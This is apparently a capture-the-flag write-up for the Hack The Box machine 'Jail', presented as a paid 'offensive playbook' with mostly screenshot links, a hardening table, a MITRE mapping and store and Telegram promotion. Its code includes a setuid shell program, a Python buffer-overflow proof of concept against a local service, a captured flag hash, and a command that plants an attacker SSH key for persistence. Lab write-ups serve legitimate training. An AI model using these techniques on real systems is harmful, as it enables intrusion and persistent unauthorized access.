# ⚡ SecLabs Playbook: Jail

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Insane-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Jail** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Jail` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Insane |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

```jsx
// suidme.c  (eleva a EUID del propietario del fichero y abre /bin/sh)
#include <unistd.h>
int main(){ setuid(geteuid()); setgid(getegid()); execl("/bin/sh","sh","-p",NULL); }

```

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

```jsx

gdb -q ./jail7411
(gdb) set follow-fork-mode child
(gdb) set detach-on-fork off
(gdb) handle SIGSEGV stop
(gdb) run

python3 - <<'PY'
import sys, struct, time, socket
HOST, PORT = '127.0.0.1', 7411
s = socket.create_connection((HOST, PORT))
s.recv(1024)
s.sendall(b'DEBUG\n')         # por si quieres leer el leak (no es imprescindible ya)
time.sleep(0.05)
s.sendall(b'USER admin\n')
time.sleep(0.05)

offset = 28
payload  = b'A'*offset
payload += struct.pack('<I', 0x42424242)  # EIP = 0x42424242

s.sendall(b'PASS ' + payload + b'\n')
time.sleep(0.1)
s.close()
PY

```

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

c38c9040418769c0df724e6db637b25b

![step_17.png](./images/step_17.png)

```jsx
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGg6TH1G3U++waOWUP67XGSh/7I79jnUJ/TpXx6ZLvUd hacker@hacker" >> ~/.ssh/authorized_keys
```

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

![step_23.png](./images/step_23.png)

![step_24.png](./images/step_24.png)

![step_25.png](./images/step_25.png)

![step_26.png](./images/step_26.png)

![step_27.png](./images/step_27.png)

![step_28.png](./images/step_28.png)

![step_29.png](./images/step_29.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
